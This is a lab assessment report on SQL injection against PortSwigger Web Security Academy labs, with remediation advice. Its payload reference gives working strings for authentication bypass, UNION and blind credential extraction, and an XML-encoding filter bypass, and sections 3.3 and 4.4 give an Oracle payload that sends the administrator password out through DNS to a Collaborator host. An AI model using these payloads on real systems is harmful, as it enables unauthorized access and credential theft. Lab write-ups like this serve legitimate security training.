# Web Application Security Assessment: SQL Injection (SQLi)

**Prepared by:** Radha Sudam Kadam  
**Assessment Date:** December 2026  
**Target Environment:** PortSwigger Web Security Academy (Controlled Lab Environment)  
**Testing Methodology:** OWASP Web Security Testing Guide (WSTG-INPV-05)  
**Tools Utilized:** Burp Suite Professional (Proxy, Repeater, Collaborator), Microsoft Edge with FoxyProxy  

---

## 1. Executive Summary

During a structured web application security assessment of the PortSwigger Web Security Academy SQL Injection lab suite, multiple high-severity SQL injection vulnerabilities were identified and verified across query parameters, session tracking cookies, and XML-formatted request bodies. 

Insufficient input validation and direct string concatenation into backend SQL queries enabled unauthorized data retrieval, authentication bypass, database schema enumeration, and out-of-band (OAST) DNS data exfiltration. If present in a production environment, these vulnerabilities would allow an unauthenticated attacker to compromise administrative accounts, exfiltrate sensitive user credentials, and bypass application-level security controls.

---

## 2. Vulnerability Classification & Risk Rating

| Attribute | Classification / Standard |
| :--- | :--- |
| **Vulnerability Name** | SQL Injection (In-Band `UNION`, Blind, and Out-of-Band DNS Exfiltration) |
| **Overall Severity** | **Critical** |
| **OWASP Top 10** | A03:2021 / A05:2025 – Injection |
| **CWE Mapping** | CWE-89: Improper Neutralization of Special Elements used in an SQL Command |
| **CAPEC Mapping** | CAPEC-66: SQL Injection |
| **WASC Threat Classification** | WASC-19: SQL Injection |

---

## 3. Technical Findings & Exploitation Methodology

### 3.1 In-Band SQL Injection (`WHERE` Clause & Authentication Bypass)
* **Affected Vectors:** Product category filter parameters (`category`) and login authentication forms (`username` / `password`).
* **Root Cause:** User-controlled input was interpolated directly into SQL queries without parameterization, permitting control characters (`'`) and inline SQL comments (`--` or `#`) to alter query logic.
* **Proof of Concept:**
  * **Filter Bypass:** Injecting `' OR 1=1--` into the category parameter forced the `WHERE` clause to evaluate as unconditionally true, exposing unreleased and hidden inventory items.
  * **Authentication Bypass:** Injecting `administrator'--` into the username field terminated the query prior to password verification, granting immediate administrative session access.

### 3.2 `UNION`-Based SQL Injection & Database Enumeration
* **Affected Vector:** Application endpoints returning query results directly within the HTTP response body (`GET /filter?category=`).
* **Methodology:**
  1. **Column Count Determination:** Utilized `ORDER BY` increments and `UNION SELECT NULL` probes to identify the exact number of columns returned by the original query.
  2. **Data Type Verification:** Substituted string literals (`'a'`) into each `NULL` position to confirm which columns accepted text output.
  3. **Schema & Credential Extraction:** Queried database metadata (`information_schema.tables`, `information_schema.columns`, `version()`, and `dual` on Oracle backends) to enumerate user tables and extract stored `administrator` credentials directly into the HTTP response.
* **Sample Payload:**
  ```sql
  ' UNION SELECT username, password FROM users--
  ```

### 3.3 Out-of-Band (OAST) SQL Injection via DNS Exfiltration
* **Affected Vector:** Asynchronous backend query processing the `TrackingId` session cookie on an Oracle database, producing no visible response differences, errors, or latency delays.
* **Root Cause:** Oracle's XML parser (`xmltype` and `EXTRACTVALUE`) evaluated external parameter entities (`SYSTEM`), enabling crafted SQL payloads to concatenate query output into an outbound DNS subdomain lookup.
* **Proof of Concept (OAST DNS Exfiltration):**
  ```sql
  x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.COLLABORATOR-SUBDOMAIN.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--
  ```
* **Verification:** Monitoring Burp Collaborator captured incoming Type A DNS lookup requests containing the exfiltrated `administrator` password prefixed to the Collaborator domain, confirming asynchronous SQL execution and data extraction.

### 3.4 WAF / Filter Bypass via XML Encoding
* **Affected Vector:** Stock check endpoint (`POST /product/stock`) accepting XML-formatted payloads (`<productId>`, `<storeId>`).
* **Methodology:** Application-layer filters blocked standard SQL keywords (`UNION`, `SELECT`) in cleartext. Encoding characters into XML hex/decimal entities bypassed the perimeter filter while the backend XML parser decoded the payload prior to SQL execution.

---

## 4. Comprehensive SQL Injection Payload Reference

### 4.1 `WHERE` Clause & Authentication Bypass
* **Boolean Filter Bypass (`WHERE` clause):**
  ```sql
  ' OR 1=1--
  ```
* **Authentication Bypass (Comment out password check):**
  ```sql
  administrator'--
  ```

### 4.2 `UNION`-Based Enumeration & Extraction
* **Column Count Enumeration (`ORDER BY`):**
  ```sql
  ' ORDER BY 1--
  ' ORDER BY 2--
  ' ORDER BY 3--
  ```
* **Column Count & Type Discovery (`UNION SELECT`):**
  ```sql
  ' UNION SELECT NULL, NULL--
  ' UNION SELECT 'a', 'b'--
  ```
* **Database Version & Schema Discovery (PostgreSQL / MySQL):**
  ```sql
  ' UNION SELECT version(), NULL--
  ' UNION SELECT table_name, NULL FROM information_schema.tables--
  ' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users'--
  ```
* **Database Version & Schema Discovery (Oracle):**
  ```sql
  ' UNION SELECT banner, NULL FROM v$version--
  ' UNION SELECT table_name, NULL FROM all_tables--
  ' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name='USERS'--
  ```
* **Credential Extraction (`users` table):**
  ```sql
  -- PostgreSQL / MySQL / SQLite
  ' UNION SELECT username, password FROM users--

  -- Oracle (concatenated into one column)
  ' UNION SELECT username || '~' || password FROM users--
  ```

### 4.3 Blind SQL Injection (Boolean, Error-Based & Time Delays)
* **Conditional Response (`TrackingId` cookie):**
  ```sql
  ' AND '1'='1
  ' AND '1'='2
  ```
* **Conditional Error-Based Extraction (Oracle `TO_CHAR(1/0)`):**
  ```sql
  '||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
  '||(SELECT CASE WHEN (LENGTH(password)>19) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
  '||(SELECT CASE WHEN (SUBSTR(password,1,1)='a') THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
  ```
* **Time-Based Delay (PostgreSQL):**
  ```sql
  '%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--
  ```

### 4.4 Out-of-Band (OAST) DNS Interaction & Exfiltration (Oracle)
* **Out-of-Band DNS Interaction (`EXTRACTVALUE` + `xmltype`):**
  ```text
  x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//COLLABORATOR-SUBDOMAIN.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--
  ```
* **Out-of-Band DNS Data Exfiltration (`administrator` password):**
  ```text
  x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.COLLABORATOR-SUBDOMAIN.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--
  ```

### 4.5 WAF / Filter Bypass via XML Encoding
* **Stock Check Endpoint (`POST /product/stock`):**
  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <stockCheck>
    <productId>1</productId>
    <storeId>&#85;&#78;&#73;&#79;&#78; &#83;&#69;&#76;&#69;&#67;&#84; NULL--</storeId>
  </stockCheck>
  ```

---

## 5. Business Impact

* **Full Authentication Compromise:** Attackers can extract plaintext or hashed administrative credentials and hijack privileged application accounts.
* **Unauthorized Data Disclosure:** Sensitive customer records, internal configuration data, and database schemas can be enumerated in full.
* **Regulatory & Compliance Exposure:** Unmitigated SQL injection violates baseline security controls mandated under **PCI DSS (Requirement 6.2.4)**, **OWASP ASVS (v4.0 Section 5.3)**, **ISO/IEC 27001**, and **NIST SP 800-53 (SI-10)**.

---

## 6. Remediation Recommendations

### Primary Control: Parameterized Queries (Prepared Statements)
Eliminate dynamic string concatenation in all database access layers. Ensure user-supplied values are strictly bound as parameters so the database engine treats input exclusively as data rather than executable SQL syntax.

* **Vulnerable Pattern (PHP / PDO):**
  ```php
  $stmt = $pdo->query("SELECT * FROM users WHERE username = '" . $_POST['username'] . "'");
  ```
* **Remediated Pattern (PHP / PDO):**
  ```php
  $stmt = $pdo->prepare("SELECT * FROM users WHERE username = :username");
  $stmt->execute(['username' => $_POST['username']]);
  ```

### Defense-in-Depth Controls
1. **Least Privilege Database Accounts:** Restrict the web application's database user permissions so it cannot access system metadata tables (`information_schema`, `ALL_TABLES`) or execute administrative/file-system functions.
2. **Disable External XML Entity Resolution:** Configure XML parsers on both application servers and database engines (such as Oracle `xmltype`) to disallow DTDs and external `SYSTEM` entities.
3. **Centralized Error Handling:** Suppress verbose database stack traces and `HTTP 500` error details in production responses, returning generic error messages to clients.
4. **Canonical Input Validation:** Decode input completely (including URL and XML entity decoding) before applying strict allowlist validation rules.

---

## 7. Evidence & Artifacts

* `screenshots/01-union-extraction.png` — *`UNION SELECT` extraction of `administrator` credentials directly in the Burp Repeater HTTP response.*
* `screenshots/02-oast-dns-exfiltration.png` — *Burp Collaborator log capturing the exfiltrated `administrator` password inside an outbound Type A DNS lookup.*